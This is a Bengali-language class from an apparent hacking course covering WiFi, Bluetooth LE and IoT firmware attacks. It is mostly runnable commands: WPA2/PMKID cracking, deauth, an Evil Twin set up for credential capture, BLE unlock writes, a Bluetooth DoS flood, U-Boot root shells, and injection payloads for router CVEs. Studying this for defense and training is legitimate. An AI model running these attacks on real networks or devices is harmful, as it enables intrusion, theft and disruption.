# ক্লাস ২৩: Wireless ও IoT Hacking — WiFi, Bluetooth ও Firmware 📡

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Linux, Networking basics, Python

---

## 🎯 এই ক্লাসে যা শিখবেন

- WiFi attacks (WPA2 crack, PMKID, Evil Twin)
- Bluetooth LE ও BLE attacks
- IoT device firmware extraction ও analysis
- UART/JTAG hardware debugging
- RF attacks (replay, jamming)
- CVE examples from real IoT devices

---

## ১. WiFi Hacking — WPA2

```bash
# ─── Hardware Setup ───────────────────────────────────────
# Recommended adapter: Alfa AWUS036ACH (monitor mode + injection)
# Alternative: TP-Link TL-WN722N v1

# Monitor mode enable:
airmon-ng check kill
airmon-ng start wlan0
# → wlan0mon তৈরি হবে

# ─── Target Scan ─────────────────────────────────────────
airodump-ng wlan0mon
# BSSID, Channel, ESSID দেখুন

# ─── Handshake Capture ─────────────────────────────────────
airodump-ng -c CHANNEL --bssid TARGET_BSSID -w capture wlan0mon

# ─── Deauth Attack (handshake force করুন) ────────────────
# নতুন terminal এ:
aireplay-ng -0 5 -a TARGET_BSSID -c CLIENT_MAC wlan0mon
# → Client disconnect → reconnect → handshake!

# ─── Crack WPA2 Handshake ────────────────────────────────
aircrack-ng capture-01.cap -w /usr/share/wordlists/rockyou.txt
# অথবা hashcat (GPU - much faster!):
hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=15
hcxpcapngtool -o hash.hc22000 dump.pcapng
hashcat -a 0 -m 22000 hash.hc22000 rockyou.txt
```

---

## ২. PMKID Attack (No Handshake Needed!)

```bash
# PMKID = packet এ থাকে (client disconnect করা লাগে না!)
# hcxdumptool v6+ এ built-in

# ─── PMKID Capture ───────────────────────────────────────
hcxdumptool -i wlan0mon -o pmkid.pcapng \
  --enable_status=1 \
  --filterlist_ap=target_bssid.txt  # specific AP target

# ─── Convert ─────────────────────────────────────────────
hcxpcapngtool -o hash.hc22000 pmkid.pcapng
# অথবা:
hcxpcapngtool --hccapx hash.hccapx pmkid.pcapng

# ─── Crack ───────────────────────────────────────────────
hashcat -a 0 -m 22000 hash.hc22000 wordlist.txt
hashcat -a 3 -m 22000 hash.hc22000 "?d?d?d?d?d?d?d?d"  # 8-digit number
```

---

## ৩. Evil Twin Attack

```bash
# Evil Twin = Target AP এর নকল তৈরি → victim connect করে → traffic intercept

# hostapd-wpe (WPA Enterprise Evil Twin):
# ─────────────────────────────────────
# ঠিকমতো configured:
# /etc/hostapd-wpe/hostapd-wpe.conf

# Simpler: airbase-ng:
airbase-ng -e "TARGET_SSID" -c 6 wlan0mon
# → at0 interface তৈরি

# DHCP server on at0:
dnsmasq --interface=at0 --dhcp-range=192.168.1.2,192.168.1.254

# Traffic forward করুন:
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
echo 1 > /proc/sys/net/ipv4/ip_forward

# DNS spoof করুন (credential capture):
bettercap -iface at0 -caplet hstshijack/hstshijack

# Automated: Bettercap Wi-Fi Evil Twin:
sudo bettercap
net.probe on
wifi.recon on
wifi.ap  # AP mode activation
```

---

## ৪. Bluetooth LE (BLE) Hacking

```bash
# BLE = Bluetooth Low Energy (IoT devices, fitness trackers, locks)

# ─── BLE Scanner ──────────────────────────────────────────
sudo hcitool lescan              # basic scan
sudo bluetoothctl scan on

# ─── GATTacker (advanced BLE proxy) ─────────────────────
npm install -g gattacker
gattacker scan  # device discover
gattacker clone TARGET_MAC  # clone device profile!
gattacker advertise  # আপনার device হিসেবে advertise

# ─── BLE packet sniff (Wireshark) ─────────────────────────
# Ubertooth One hardware দিয়ে:
ubertooth-btle -f -c capture.pcap &
wireshark -i /dev/stdin -k < <(ubertooth-btle -f -p)

# ─── gatttool — attributes read/write ─────────────────────
gatttool -b TARGET_MAC -I
  > connect
  > primary  # services আছে কি দেখুন
  > char-read-hnd 0x0002  # characteristic পড়ুন
  > char-write-cmd 0x0003 01  # command পাঠান!

# ─── BLE Auth Bypass ─────────────────────────────────────
# Many IoT devices: no authentication!
# Just write to "lock" characteristic: 01 = unlock!
# Real vulnerability: smart locks, baby monitors

# ─── Bluetooth Classic (BR/EDR) ──────────────────────────
# BlueSmack (DoS):
l2ping -i hci0 -s 600 TARGET_MAC

# BlueBorne (RCE — old devices):
# CVE-2017-1000251 (Linux kernel), CVE-2017-0781 (Android)
```

---

## ৫. IoT Firmware Analysis

```bash
# ─── Firmware Extraction Methods ─────────────────────────
# Method 1: Vendor website → firmware download
# Method 2: OTA update intercept (Burp + router)
# Method 3: UART console → firmware dump
# Method 4: SPI flash chip → hardware extraction

# ─── Firmware Unpack (binwalk) ────────────────────────────
binwalk firmware.bin           # content identify
binwalk -e firmware.bin        # extract!
binwalk -Me firmware.bin       # recursive extract

# Typical output:
# DECIMAL  HEX      DESCRIPTION
# 0        0x0      uImage header
# 64       0x40     gzip compressed data
# 131072   0x20000  SquashFS filesystem

# ─── Filesystem Analysis ─────────────────────────────────
cd _firmware.bin.extracted/
ls  # squashfs-root/

# Hardcoded credentials:
grep -r "password\|passwd\|secret\|admin\|root" squashfs-root/etc/ 2>/dev/null
find squashfs-root/ -name "*.conf" -exec cat {} \;

# Private keys:
find squashfs-root/ -name "*.pem" -o -name "*.key" -o -name "*.crt"

# ─── Emulate Firmware (QEMU) ──────────────────────────────
# FirmAE বা FAT (Firmware Analysis Toolkit):
git clone https://github.com/pr0v3rbs/FirmAE
./run.sh -r TARGET firmware.bin  # emulate!
# → Web interface accessible: http://192.168.0.1/
```

---

## ৬. UART ও JTAG

```bash
# UART = Serial console on IoT devices → root shell!
# JTAG = Debug interface → full memory access

# ─── UART Setup ──────────────────────────────────────────
# Hardware:
# - Logic Analyzer (সালে pins identify করুন)
# - USB UART adapter (CH340, PL2303, FTDI)
# - Jumper wires

# TX, RX, GND pins identify করুন:
# Logic Analyzer → 3.3V signal দেখুন (data কখন যাচ্ছে)

# Baud rate খুঁজুন (common: 115200, 9600, 38400):
screen /dev/ttyUSB0 115200  # try করুন
minicom -s  # configure baud rate

# ─── Boot interruption ────────────────────────────────────
# Power on → UART console → U-Boot এ interrupt করুন
# "Press any key to stop autoboot"
# → U-Boot shell! Bootargs বদলান:
# setenv bootargs "${bootargs} init=/bin/sh"
# bootm  # → root shell!

# ─── JTAGulator tool ─────────────────────────────────────
# JTAG pins identify করতে:
# JTAGulator connected → all possible pins probe
```

---

## ৭. Real IoT CVE Analysis

```
CVE-2021-20090 — Buffalo/Arcadyan Router Path Traversal
Impact: Authentication bypass
Payload: GET /images/../cgi-bin/luci → shell access!

CVE-2020-25506 — D-Link DSR Routers
Impact: RCE via command injection in CGI
Payload: ping=1;id;

CVE-2021-41773 — Apache (not IoT but similar)
Impact: Path traversal + RCE

Real IoT Attack Steps:
1. firmware download (vendor website)
2. binwalk -e → filesystem extract
3. grep hardcoded credentials
4. Find web interface binary: httpd, lighttpd
5. Reverse engineer with Ghidra
6. Find: authentication bypass, command injection
7. CVE submit or Bug Bounty!

Resource: routersecurity.org/cve.pdf
```

---

## ✅ চেকলিস্ট

- [ ] Monitor mode enable করে handshake capture করেছি
- [ ] PMKID attack করেছি
- [ ] hashcat দিয়ে WPA2 crack করেছি
- [ ] BLE device scan করেছি
- [ ] binwalk দিয়ে firmware extract করেছি
- [ ] Firmware তে hardcoded credentials খুঁজেছি
- [ ] UART concept বুঝি
- [ ] FirmAE দিয়ে firmware emulate করার চেষ্টা করেছি

---

[⬅️ Class 22: OSINT](class-22.md) | [🏠 হোম](README.md) | [➡️ Class 24: Threat Intelligence](class-24.md)
